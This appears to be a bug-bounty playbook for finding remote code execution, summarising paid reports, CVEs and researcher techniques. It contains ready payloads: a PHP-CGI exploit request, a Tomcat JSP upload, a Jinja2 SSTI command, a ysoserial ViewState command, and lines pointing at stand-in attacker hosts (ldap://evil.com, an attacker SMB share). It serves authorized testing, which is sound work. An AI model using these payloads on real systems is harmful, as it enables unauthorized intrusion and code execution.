- **Elasticsearch Painless via `sort_query` ($7000, #3694007):** unallowlisted Painless script in a sort/script field. Confirm as an oracle first — script return value reorders results (`doc['x'].value > 0 ? 1 : 0`), then escalate to `Runtime.getRuntime().exec(...)` where sandbox permits.
- **Steam `partner` assert→eval (#518348):** a param named a PHP function to call; `assert()` invoked `eval()` → arbitrary PHP. Hunt any "call this function/method by name" param.
- **GitLab Kramdown unsafe inline options ($20,000, #1125425):** wiki markdown with inline `{::options ...}` enabled `template`/`parse_block_html` → arbitrary Ruby. **WikiCloth lua sandbox escape ($3000, #1401444):** lua in wiki pages escapes the sandbox when `rubyluabridge` is present.
- **8x8 Jint→Newtonsoft TypeNameHandling ($3000, #3861550):** server-side JS template exposed a Newtonsoft `JsonSerializer`; coerce `TypeNameHandling` via overload resolution → arbitrary .NET type deserialization. Watch for native host objects leaking into any embedded JS/template engine.

### Apache Tomcat write-enabled default servlet (CVE-2024-50379 / CVE-2025-24813)

When the default servlet is `readonly=false`, a file written via `PUT` can be executed. Two variants: (1) **CVE-2024-50379/2025-24813 race** — PUT a JSP under a name that collides case-insensitively (Windows) or via partial PUT + file-based session persistence, then request it as a compiled JSP. Paid $4323 (#3031518); also #2905013.
```
PUT /uploads/shell.jsp HTTP/1.1      # if plain PUT of .jsp works → direct RCE
# CVE-2025-24813 partial PUT: write a serialized session to Tomcat's file store,
# then set JSESSIONID to trigger deserialization of the uploaded gadget.
```
**Detection:** `OPTIONS /` lists `PUT`; `curl -X PUT http://t/test.txt -d x` returns 201/204 → writable. Always re-probe for `.jsp`/partial-PUT after a benign PUT succeeds.

### Electron / desktop-client RCE (shell.openExternal, URL schemes, HTML notifications)

Desktop apps built on Electron turn an XSS/malicious-link/notification into native code execution — chain from a web-content primitive to the host.

- **`shell.openExternal()` with no protocol allowlist (Rocket.Chat $?, #1781102 / #924151):** a crafted link/XSS calls `shell.openExternal("file:///...")` or an SMB/`ms-msdt:` URI → launches local/remote binary. Fix is an allowlist, so test `file://`, `\\attacker\share\x.exe`, custom schemes.
- **Jitsi Desktop URL scheme (CVE-2022-43550, $777, #1692603):** malicious `jitsi-meet://` arg injected into the browser-launch command on Windows → command injection.
- **Slack HTML notifications (#816156) / Nextcloud `nc://open` (#1720043):** unsanitized notification/deep-link content executes in a context without `contextIsolation`/`nodeIntegration:false`.
- **Node `--inspect` DNS rebinding (#1574078 / #1710652):** invalid/octal IPs bypass `IsAllowedHost`, reaching the debugger → RCE. **BatBadBut CVE-2024-27980 bypass (#2461831):** `child_process.spawn/spawnSync` on Windows runs `.bat`/`.cmd` with injected args even without `shell:true`.

### Second-order SSTI via stored profile fields rendered in emails

A `name`/`first name`/`business name` field that passes through server-side template rendering for a welcome/promo/notification email executes there, not in the original request. Glovo name-field SSTI → RCE (#1104349). Register with `{{7*7}}`/`${7*7}`/`#{7*7}` in profile fields and read the resulting email; `49` confirms. Pairs with `hunt-ssti`.

### CI/CD pipeline RCE (cross-ref `hunt-cicd`)

Mentioned here because the primitive is attacker-bytes→exec on build infra: GitHub Actions command injection via PR title/name (`${{ github.event.pull_request.title }}` into `run:`, #2471956), and CI build-cache poisoning (Mozilla fxa $8000, #2255750 — re-upload a modified cache artifact → RCE + secret exfil). Owned by `hunt-cicd`; route there for the full matrix.

---

## Techniques From Researcher Blogs

Generalizable primitives distilled from long-form researcher write-ups — sink + probe + detection + escalation, source inline. (Note: the two PHP-RCE posts below are summary-only on the live blog, pointing to the DEVCORE advisory / Phrack #72; the mechanics here are reconstructed from the well-documented CVEs.)

### PHP-CGI argument injection via charset "Best-Fit" conversion (CVE-2024-4577, and the CVE-2012-1823 original)
Source: https://blog.orange.tw/posts/2024-06-cve-2024-4577-yet-another-php-rce/

When PHP runs as a CGI binary (`php-cgi.exe` — XAMPP-on-Windows default — or any `cgi-bin/php`), a query string containing no unescaped `=` is parsed into **command-line arguments**. CVE-2012-1823 patched this by escaping `-`, but on Windows the code-page "Best-Fit" conversion maps a **soft hyphen `0xAD`** (and other look-alikes) to a real `-` *after* the escape check runs — so `%AD` smuggles a leading-dash argument past the 12-year-old patch. Unauthenticated.

**Detection:**
- Windows + PHP, with a `php-cgi.exe` / `cgi-bin` handler reachable (XAMPP default: `/php-cgi/php-cgi.exe`). `Server:` banner Apache + PHP on Windows is the tell.
- Benign probe: `GET /test.php?%ADd+phpinfo=1` — an alternate/forced phpinfo render or a parse difference confirms arg injection.

**Exploit (unauth RCE):**
```
POST /php-cgi/php-cgi.exe?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input HTTP/1.1
Content-Type: application/x-www-form-urlencoded

<?php system('whoami'); ?>
```
Injected CLI args `-d allow_url_include=1 -d auto_prepend_file=php://input` make PHP prepend-and-execute the request body. Other useful smuggled INI: `-d cgi.force_redirect=0`, `-d cgi.redirect_status_env`.

**Generalizes to:** any tool reached through a layer that re-encodes bytes (code-page/charset normalization, Unicode NFKC, double URL-decode) *after* a security check — the "parse differential via encoding" class. When input is validated in one charset and consumed in another, re-test with look-alike/Best-Fit characters (`0xAD`→`-`, full-width forms, overlong UTF-8). Pairs with the leading-dash smuggling in the paid-reports section above.

### PHP-FPM PATH_INFO underflow → CGI-env overwrite → INI-chain RCE (CVE-2019-11043)
Source: https://blog.orange.tw/posts/2019-10-an-analysis-and-thought-about-recently/

A newline in `PATH_INFO` makes `fastcgi_split_path_info` yield an empty value; with `cgi.fix_pathinfo` the pointer arithmetic underflows and PHP-FPM writes a null byte before the CGI-env buffer, letting you overwrite env vars and **forge `PHP_VALUE`**. A forged `PHP_VALUE` injects arbitrary php.ini directives → RCE.

**Vulnerable nginx+php-fpm fingerprint:**
- `fastcgi_split_path_info ^(.+\.php)(/.+)$;` present AND `fastcgi_param PATH_INFO ...` set, with the `try_files`/`-f` existence check removed. This is the "copy-pasted from StackOverflow" snippet — deleting a single `try_files` line from a stock Ubuntu apt install is enough to be vulnerable.

**Detection (non-destructive first):**
- If a `phpinfo()` page exists: `GET /info.php/%0a.php` and check whether `$_SERVER['PATH_INFO']` is corrupted.
- Otherwise: put a single newline in PATH_INFO and grow PATH_INFO/QUERY_STRING lengths; a PHP-FPM crash (502) signals the underflow fired.
- Clean success oracle: force `PHP_VALUE\nsession.auto_start=1` and watch for a new `Set-Cookie: PHPSESSID` in the response.

**INI gadget chain to code exec** (built to fit the per-directive length constraint): `short_open_tag=1`, `html_errors=0`, `log_errors=1`, `error_reporting=2`, `include_path=/tmp`, `error_log=/tmp/x`, plus the `output_handler`/`extension_dir="<?=\`"` + `extension="$_GET[a]\`?>"` trick that drops a PHP tag into a log file which is then included → `?a=<cmd>`.

**Generalizes to:** any FastCGI/CGI front-end where a reverse proxy and the interpreter disagree on request-field boundaries (env/arg smuggling). Whenever a proxy rewrites PATH_INFO/SCRIPT_NAME, test newline and length-padding to shift downstream buffers.

---

## Related Skills & Chains

- **`hunt-ssti`** — Template engines that hit `eval()`/`exec()`/`os.system()` are RCE hiding behind a render call. Chain primitive: Jinja2 `{{config.__class__.__init__.__globals__['os'].popen('id').read()}}` reflected in email-template preview → unauthenticated RCE as the worker process.
- **`hunt-file-upload`** — File-write primitives become RCE when the upload directory is web-served, processed by a deserializer, or loaded by a `.htaccess`/`web.config`. Chain primitive: SVG/PHP polyglot bypasses MIME check → direct `GET /uploads/shell.php?cmd=id` → RCE; or DOCX with `phar://` stream wrapper → PHP object deserialization → RCE.
- **`hunt-ssrf`** — When the RCE primitive lives on an internal-only endpoint (admin console, internal Redis, Jenkins script-console), gate it through an SSRF. Chain primitive: external SSRF → `http://127.0.0.1:8080/manage/scriptText` (Jenkins/Tomcat) → Groovy `Runtime.exec` → RCE; or SSRF → `gopher://redis:6379` write to crontab → RCE.
- **`hunt-aspnet`** — ASP.NET ViewState deserialization is a giant RCE class behind a known `__VIEWSTATE` parameter. Chain primitive: machineKey recovery (or leaked `<machineKey>` from `web.config` disclosure) → `ysoserial.net -p ViewState -g TypeConfuseDelegate` → RCE as `IIS APPPOOL\<name>`.
- **`security-arsenal`** — Reach for the deserialization payload tree (ysoserial Java gadget chains, ysoserial.net for .NET ViewState/BinaryFormatter, Python pickle `__reduce__`, Ruby Marshal, PHP `phar://` metadata, Node `node-serialize` IIFE) the moment you have a sink that accepts serialized bytes.
- **`triage-validation`** — Apply the Pre-Severity Gate before claiming Critical. A "blind RCE" that turns out to be file-write-only with no execution path is not RCE; a sandboxed eval that can't reach `os` is at best Medium SSTI. Prove `whoami`/OOB DNS callback with a unique marker before writing the report.

---

## Cutting-edge techniques (webhacklist.com corpus)

> Peer-voted top techniques and recent research. Fetch the URL when a technique looks directly applicable to a target.

### Python dirty arbitrary file write → RCE via .so/.pyc overwrite (2025)
- **What:** escalate arbitrary file write in Python applications to RCE by writing `.so` shared objects or overwriting `.pyc` bytecode files that get imported
- **When to use:** you have an arbitrary file write primitive in a Python app (path traversal in upload, zip extraction, etc.) but no direct code execution
- **Key insight:** write a malicious `.so` file to a location on `sys.path` with a name that shadows a commonly-imported module (e.g., `json.cpython-312-x86_64-linux-gnu.so`) — next `import json` loads your code; alternatively overwrite an existing `.pyc` file with modified bytecode. No need to write `.py` files or reach `eval()`
- URL: https://siunam321.github.io/research/python-dirty-arbitrary-file-write-to-rce-via-writing-shared-object-files-or-overwriting-bytecode-files/

### SharePoint ToolShell — one-request PreAuth RCE chain (2025)
- **What:** CVE-2025-53770 — pre-authentication RCE on Microsoft SharePoint Server via a single HTTP request, chaining multiple vulnerabilities
- **When to use:** target runs SharePoint Server — check version and test for the specific endpoint
- **Key insight:** chain of bugs in SharePoint's tool infrastructure that bypasses authentication and reaches a code execution sink in a single request — no user interaction, no credentials needed. Check for unpatched SharePoint instances (extremely common in enterprise)
- URL: https://blog.viettelcybersecurity.com/sharepoint-toolshell/

### iconv CVE-2024-2961: glibc charset conversion → PHP RCE (2024)
- **What:** exploit a buffer overflow in glibc's `iconv()` function to achieve RCE in PHP applications — any PHP code path that converts character encodings is a potential sink
- **When to use:** target runs PHP on Linux with glibc — any `iconv()`, `mb_convert_encoding()`, or file operation with charset conversion
- **Key insight:** glibc's iconv has a buffer overflow when converting to `ISO-2022-CN-EXT` — PHP uses iconv internally for `mb_convert_encoding()`, `php://filter` with `convert.iconv`, and file uploads with charset detection. Craft input that triggers the charset conversion path → heap overflow → arbitrary write → RCE. Works on any PHP app using affected glibc versions
- URL: https://www.ambionics.io/blog/iconv-cve-2024-2961-p3

### Remote Code Execution with Spring Properties (2024)
- **What:** achieve RCE on Spring Boot applications by manipulating Spring properties/configuration — environment endpoint, actuator, or property injection
- **When to use:** target uses Spring Boot — check for exposed actuator endpoints (`/env`, `/configprops`, `/restart`) or property injection via request parameters
- **Key insight:** Spring properties can configure arbitrary class loading and JNDI lookups; setting `spring.cloud.bootstrap.location` or `spring.datasource.url` to a malicious URL triggers JNDI/ClassPath loading → RCE. Even without actuator, some apps bind request parameters to Spring properties — `POST /endpoint?spring.datasource.url=ldap://evil.com/a` can reach JNDI
- URL: https://srcincite.io/blog/2024/11/25/remote-code-execution-with-spring-properties.html

### Ruby 3.4 Universal RCE Deserialization Gadget Chain (2024)
- **What:** new universal gadget chain for Ruby 3.4's `Marshal.load` — works on default Ruby stdlib with no additional gems required
- **When to use:** target uses Ruby and accepts serialized data (cookies, cache entries, API parameters) — Ruby's `Marshal.load` on untrusted input
- **Key insight:** the new chain uses only Ruby stdlib classes (no gem dependencies like previous chains), making it universal across all Ruby 3.4 installations; `Marshal.load(user_input)` anywhere in the app = instant RCE. Check for: Ruby session cookies using Marshal (default in older Rails), Redis/Memcache entries with Marshal, any `Marshal.load` in API parameter handling
- URL: https://nastystereo.com/security/ruby-3.4-deserialization.html

### CVE-2024-4577: PHP-CGI argument injection (2024)
- **What:** argument injection in PHP running as CGI on Windows — bypass the CVE-2012-1823 fix by exploiting Windows character encoding ("Best Fit" mapping)
- **When to use:** target runs PHP in CGI mode on Windows (XAMPP, custom IIS+PHP setups, legacy applications)
- **Key insight:** Windows "Best Fit" character mapping converts Unicode soft hyphen (`%AD`) to a real hyphen (`-`), bypassing PHP's CVE-2012-1823 patch that blocks `-` in query strings → `?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input` → pass arbitrary PHP config via CLI args → RCE. Massively exploited in the wild
- URL: https://blog.orange.tw/posts/2024-06-cve-2024-4577-yet-another-php-rce/

### Veeam Backup RCE: domain-level via blacklist bypass (2025)
- **What:** CVE-2025-23120 — pre-auth RCE on Veeam Backup & Replication by bypassing the deserialization blacklist with a new gadget chain
- **When to use:** target runs Veeam Backup & Replication — extremely common in enterprise environments
- **Key insight:** Veeam uses a blacklist-based approach to block dangerous deserialization gadgets, but the researchers found new gadget chains not on the blacklist — the report demonstrates why blacklist-based deserialization protection always fails eventually; test with the new gadget chain against unpatched Veeam instances
- URL: https://labs.watchtowr.com/by-executive-order-we-are-banning-blacklists-domain-level-rce-in-veeam-backup-replication-cve-2025-23120/

### Rails unsafe reflection + deserialization → RCE via SQLite gadget (2025)
- **What:** chain unsafe reflection and deserialization in Ruby on Rails to achieve RCE using a new SQLite-based gadget
- **When to use:** target runs Rails with SQLite (common in dev/staging, some production) — any deserialization or reflection sink
- **Key insight:** the SQLite adapter in ActiveRecord provides a new deserialization gadget that doesn't require network access (unlike JNDI/LDAP chains) — the gadget writes to a local SQLite database file and uses Rails autoloading to execute the written code. Works even in network-restricted environments where JNDI-style callbacks fail
- URL: https://www.elttam.com/blog/rails-sqlite-gadget-rce

### MCP-remote RCE: CVE-2025-6514 (2025)
- **What:** critical RCE in `mcp-remote`, the npm package that bridges MCP (Model Context Protocol) clients to remote servers — any LLM tool using MCP is potentially affected
- **When to use:** target uses MCP-based AI tooling (Claude, Cursor, Windsurf, etc. with remote MCP servers) — the vulnerability is in the transport layer
- **Key insight:** the `mcp-remote` package had a vulnerability allowing a malicious MCP server to execute arbitrary code on the client machine — since MCP tools run with the user's full privileges, this means any MCP server you connect to could achieve RCE on your machine. Relevant for bug bounties on AI/LLM products that use MCP
- URL: https://jfrog.com/blog/2025-6514-critical-mcp-remote-rce-vulnerability/

### From arbitrary file write to RCE in restricted Rails apps (2024)
- **What:** systematic techniques to escalate arbitrary file write to RCE in Rails applications even with restricted environments (no shell access, restricted file system)
- **When to use:** you have a file write primitive in a Rails app but can't directly write to webroot or execute system commands
- **Key insight:** write to Rails autoload paths (`app/models/`, `app/controllers/`) — Rails autoloads Ruby files from these directories on next request; or overwrite `config/routes.rb` to add a new route pointing to your payload; or write a `.rb` file to `config/initializers/` which runs on next server restart. Even `tmp/` writes can be exploited via cache poisoning
- URL: https://blog.convisoappsec.com/en/from-arbitrary-file-write-to-rce-in-restricted-rails-apps/
